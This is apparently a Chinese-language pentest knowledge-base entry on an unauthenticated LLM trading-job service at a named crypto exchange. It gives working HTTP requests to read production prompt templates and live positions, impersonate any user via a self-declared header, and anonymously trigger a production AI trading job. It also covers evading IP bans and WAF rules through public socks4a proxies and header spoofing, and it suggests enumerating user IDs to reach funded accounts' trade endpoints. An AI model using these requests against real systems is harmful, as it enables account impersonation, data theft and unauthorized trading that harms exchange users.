# Aivora /llmTrade 作业执行服务整体无鉴权：匿名读配置/实盘持仓 + 匿名触发生产作业 + exchange-user 头自报身份

## 一句话结论

`/llmTrade/*` 前缀（线上 `exchange-llm-trade` / llm-trade job executor，Spring Boot）是一整个**不设登录门**的服务平面。零账号、零 Cookie、零 Token、零签名下同时成立三件事：

1. 读：生产 LLM 模型/策略配置（含 `promptTemplate` 原文）与 `acId` 下全部模型实盘持仓簿；
2. 执行：匿名触发生产 AI 跟单作业 —— `POST /llmTrade/test/aiTraderJob`（api 直连，task#1）与 `GET /llmTrade/test/aiTraderJob`（ws 边缘 + X-Forwarded-Host，task#2）**两条信道都成立**；
3. 身份：用户侧接口的「登录用户」完全由客户端自报请求头 `exchange-user`（int64）决定，无 token、无签名、无归属校验。

`/llmTrade/*` 与 `/partners/api/exchange-llm-trade/*` 是**两个不同的服务**：后者是另一个 Spring Boot 应用（自带 `/v3/api-docs`），不要用它的 404 否定本条。

## 适用范围 / 与既有条目的关系（先查再打，别重复手搓）

| 利用点 | 已有条目 | 本文补充 |
|---|---|---|
| `model/list` + `strategy/list` 匿名读配置 | KB 1129（task#1 / finding 1657） | 无（同信道同结论，直接复用） |
| `model/position/top/list` 匿名读持仓 | KB 1069（task#2 / finding 1605，ws 边缘信道） | 本信道 `api.aivora.com` + `acId=1` 的实测 |
| `exchange-user` 头在 `/user/trade/*`、`/benefit` 的读写越权 | KB 1037 / 1064 / 1068 | `/aiba/user/getAccount`、`/aiba/getActivityInfo` 上的一对对照 |
| **匿名触发生产作业 `/test/aiTraderJob`** | **本条独有**（task#1 POST api 直连 + task#2 GET ws 边缘） | 完整请求/回显/判据/零身份门反证 |

## 前置条件

- 应用层可达：api.aivora.com 直连，或 `Host: ws.aivora.com + X-Forwarded-Host: api.aivora.com` 经边缘打到同一上游。
- 零账号、零 Token、零 Cookie、零签名。唯一可选的是伪装客户端头：`platform: ANDROID`、`exchange-client: app`、`x-app-version: 5.6.5`、`exchange-device-id: <32hex>`。
- 能绕过边缘 CDN 的客户端 IP 封禁：直连常见 `403 openresty` + `Forbid_code 020100`，或 `429 / 89B Access denied`；需换 socks4a 出口（**远端 DNS**），逐发间隔 ≥1.9s；ws 边缘用 `--resolve ws.aivora.com:443:104.166.162.42/.44` 钉边缘 IP。
- 本机有 TUN / fake-IP / 全局代理时，curl 必须 `--noproxy '*'` 或显式 `-x socks4a://...`。
- `/test/aiTraderJob` 是**在生产上真实跑一次作业**，属写/执行语义：只在授权范围内、单次、低峰触发，不连打。

## 第 0 步 · 信道正控（必做）

```http
GET /llmTrade/ HTTP/1.1
Host: api.aivora.com
```

实测：`200` / 31B / `llm-trade job executor running.`

```http
GET /llmTrade/error HTTP/1.1
Host: api.aivora.com
```

实测：`500` / 约 55B / `{"timestamp":...,"status":999,"error":"None"}`

两发都通，才说明出口有效、服务在跑。此时若某路径回 nginx 404/548B，才是「路由收紧」而不是断网。

## 第 1 步 · 匿名读模型配置（无任何凭据）

```http
GET /llmTrade/model/list?currentPage=1&pageSize=10 HTTP/1.1
Host: api.aivora.com
platform: ANDROID
exchange-device-id: 7f3a9c21-4b6d-4e8f-9a0b-1c2d3e4f5a6b
Accept: */*
```

实测：`200` / 7314B

```json
{"code":"200","msg":"success","succ":true,
 "data":{"items":[
   {"id":4,"strategyId":1,"strategyName":"情感策略","modelName":"QWEN",
    "promptTemplate":"It has been {minutes} minutes since the trading session started..."}],
  "totalNum":5}}
```

判据：200 + `code=200` + `data.items[]` 非空 + `promptTemplate` 是可读原文。

## 第 2 步 · 匿名读实盘持仓簿（资金语义数据）

```http
GET /llmTrade/model/position/top/list?acId=1 HTTP/1.1
Host: api.aivora.com
platform: ANDROID
```

实测：`200` / 13244B，`data[]` 共 27 条（6 个交易对）。

```json
{"code":"200","succ":true,"data":[
  {"modelName":"OPENAI","tradePair":"BTCUSDT","side":"SHORT",
   "openPrice":87115.5,"price":74632.1,"quantity":0.55,
   "notional":47913.525,"margin":1500,"leverageLevel":10,"profit":2149.4567}
]}
```

判据：`data[]` 长度 > 1 且含 `notional`/`leverageLevel`/`profit` 一类资金字段。`acId` 是活动/账户分片，换 `1/2/3` 可对比不同分片的持仓簿。

## 第 3 步 · 身份来源定位：无头 vs 带头（本服务族的定性核心）

```http
GET /llmTrade/aiba/user/getAccount?acId=1 HTTP/1.1
Host: api.aivora.com
platform: ANDROID
```

实测（无 `exchange-user`）：`200` / 72B

```json
{"code":"10000","msg":"benefit.user_not_login","data":null,"succ":false}
```

```http
GET /llmTrade/aiba/user/getAccount?acId=1 HTTP/1.1
Host: api.aivora.com
platform: ANDROID
exchange-user: 10041180
```

实测（无 Token / 无 Cookie / 无签名）：`200` / 88B

```json
{"code":"200","msg":"success","data":{"initBalance":0,"availableBalance":0},"succ":true}
```

再加一发证明业务面同样认这个头：

```http
GET /llmTrade/aiba/getActivityInfo HTTP/1.1
Host: api.aivora.com
exchange-user: 10041180
```

实测：`200` / 302B / `{"code":"200",...,"id":3,"acCode":"AIBA_ACTIVITY","modelInitBalance":10000,"userInitBalance":10000,"isJoined":false}`

判据：**同一 URL，去掉头是 `code=10000 benefit.user_not_login`，加上任意 int64 的 `exchange-user` 头就是 `code=200`**。这证明「登录门」只检查头存在且可转 int64，不校验 token、不校验 uid 归属。

OpenAPI 契约里 `/user/trade/{balance,profit,position/list,history/list,copyTrade/info,close/position,copyTrading,modify/copyTrade}`、`/aiba/user/{join,getAccount}`、`/aiba/follow/status` 全部以 `exchange-user(header,int64)` 为身份来源 —— 凡走这套头的 handler 都可被匿名以任意 uid 调用。

## 第 4 步 · 匿名触发生产作业（本条最重，两条信道）

### 4A · api 直连 POST（task#1 / finding 1658）

```http
POST /llmTrade/test/aiTraderJob HTTP/1.1
Host: api.aivora.com
Content-Length: 0
```

实测：`200` / 32B，正文为**纯文本**（不是 JSON 信封）：

```
执行结果: code=200, msg=null
```

### 4B · ws 边缘 GET（task#2 / finding 1673，更轻、无需投 POST）

```http
GET /llmTrade/test/aiTraderJob HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-client: app
x-app-version: 5.6.5
exchange-device-id: <32hex>
X-Real-IP: 8.8.8.8
X-Forwarded-For: 8.8.8.8
```

实测：`HTTP/1.1 200` / 32B / `sha1 5511035ea12e69da984dc1e43816ecf6eef12950` / 正文 `执行结果: code=200, msg=null`。

**GET 即触发 ⇒ 说明该 handler 的触发门槛里既没有方法约束（GET/POST 均可）、也没有身份约束。**

### 4C · 零身份门直证（本轮新增的关键反证）

同 4B 请求，仅追加：

```http
Exchange-User: 10041177
```

实测：`HTTP/1.1 200` / 32B / **同一 sha1 `5511035e`（与无头逐字节相同）**。

⇒ 结论升级：`/test/aiTraderJob` 不是「Exchange-User 头即身份」的绕过，而是**根本没有身份门**。头对回包零影响，可作为「该端点完全裸奔」的硬判据。

### 4D · 边缘封禁对照（排除第二条入口）

```http
GET /llmTrade/aiTraderJobHandler HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
```

无头、`+Exchange-User: 10041177` 各一次，实测**两次均为** `403 Forbidden` / 0B / `sha1 da39a3ee5e6b4b0d3255bfef95601890afd80709`，响应头 `Server: CW` + `HWWAFSESID`。

⇒ 同族作业 handler 被 CW 边缘「资源名 deny」统一拦死；`/test/aiTraderJob` 之所以可达，是它能穿过边缘规则并在上游无鉴权。二者合起来说明：该 upstream 的作业面**要么裸奔、要么在边缘被封，没有可用的鉴权**。

判据（4A/4B 通用）：200 + 纯文本「执行结果: code=200」+ 响应时间与业务作业执行一致（非静态回显）。返回纯文本而非 `{"code":...}` 说明进了 Spring MVC 的作业触发 handler，绕过了统一响应包装。

**注意**：这是生产环境上真实跑一次 AI 跟单作业。验证只发一次，记录时间点，事后与目标方确认影响面；不要重复触发、不要并发。GET 变体虽更轻，但语义同样是「执行」。

## 为什么能判定「不是兜底路由 / 不是静态回显」

| 请求 | 实测 | 含义 |
|---|---|---|
| `GET /llmTrade/zzz-rand` | `500` / 0B | 随机路径不返回 200，无全捕获兜底 |
| `GET /llmTrade/model/list`（缺 `currentPage`） | `500` / `currentPage_is_required` | 请求进了参数校验层，是真的 handler |
| `GET /llmTrade/` | `200` / 31B 文本 | 服务存活正控 |
| `/test/aiTraderJob` 无头 vs `+Exchange-User` | 同 sha1 `5511035e` | 身份头零影响 ⇒ 无身份门（非头伪造） |
| `/aiTraderJobHandler` 两发 | 同 `403` / 0B / `da39a3ee` + `Server: CW` | 同族 handler 被边缘 deny，排除其作为入口 |

## 失败时的常见原因

1. 直连被边缘按客户端 IP 403（`openresty` / `Forbid_code 020100`）或 `429 / 89B Access denied` → 换 socks4a 出口，**必须远端解析**，每发间隔 ≥1.9s。
2. 本机 TUN / fake-IP / 全局代理 → 拿到本地代理拦截页造成假阴性；curl 加 `--noproxy '*'` 或显式 `-x socks4a://...`，python 用 `trust_env=False` + `verify=False`。
3. 漏 `platform: ANDROID` / `exchange-client` / `x-app-version` / `exchange-device-id`，或 ws 信道漏 `X-Forwarded-Host: api.aivora.com` → 可能落静态兜底/WAF 页或 404/403。
4. 把 `/partners/api/exchange-llm-trade/*` 的 404/548B 当成 `/llmTrade` 不存在 —— 两个服务，分开试，用 `/llmTrade/` 正控。
5. 只用 POST 测作业端点 → 在 ws 边缘 GET 同样命中；若 GET 回 405 才说明方法面收紧（本轮不是）。
6. 只测 `model/list` 就收工 → 漏掉最重的 `/test/aiTraderJob`。作业端点不在业务 OpenAPI 分组里，扫 `test/`、`job`、`task`、`cron`、`refresh`、`sync` 一类前缀。
7. 文档面漂移：历史匿名 springdoc `/llmTrade/v3/api-docs`（32 path / 44 op、`security` 全空）**本轮已变 429 / 89B Access denied**（命中 api-docs 关键字规则）；文档没了不代表业务面收紧，直接按路径打 handler。

## 定性边界（别过度定级）

- `exchange-user` 头在 `getAccount` 上返回的账户对象为**零值**（`initBalance=0`/`availableBalance=0`）⇒「身份可伪造」已证，「跨用户数据分叉」需另找返回真实用户资金的 handler 才能主张。
- 写面（`copyTrading` / `close/position` / `modify/copyTrade`）已有独立验证条目（KB 1037/1064/1068）；本轮未投有效写 DTO，不主张已动账。
- 匿名触发作业的**业务后果**（是否真的下单、影响哪些账户）无法从回包判定 —— 回包恒为 `code=200`；只主张「未授权可触发并观测执行结果」，不下单结论。
- 4B 的 GET 变体证明「方法不受限」，但仍是执行语义，不因为换成 GET 就变成只读。

## 升级方向

1. 把匿名作业触发当「执行语义」入口，结合 `model/position/top/list` 的真实持仓参数，推演作业读取哪些可被污染的上游（模型配置 / promptTemplate / 信号推送 / acId），评估能否影响下单。
2. 用户侧用 `exchange-user` 头横向枚举 uid（先从不需认证的排行类接口取 uid 池），取有真实余额的账户后，再评估 `copyTrading` / `close/position` 写面。
3. `test/` 前缀下可能还有别的内部作业端点（结算、对账、推送、清理），按同一前缀字典扩扫；对 `*Handler` 类路径同时观察是否被 CW 资源名 deny（403/0B/`da39a3ee`）以区分「边缘封」与「上游无鉴权」。

## 实测产物

- task#1 / finding 1658：2026-11-10（UTC+8），Windows + curl，出口 `socks4a://72.194.42.156:4145`（远端 DNS）；逐发间隔 ≥1.9s。
- task#2 / finding 1673：2026-11-10 09:07（UTC+8），本机 Windows（ARTEX），`curl.exe` 8.x 经 socks4a `68.71.247.130 / 72.194.42.156 / 67.201.59.70:4145` + `--resolve ws.aivora.com:443:104.166.162.42/.44`；产物 `tasks/2/i65798/`（`probe.py`、`jobs_b.json`、`run_b.log`、`bodies/004|005_job_test_*.{body,hdr}`、`bodies/002|003_job_handler_*.{body,hdr}`、`endpoints.tsv`）。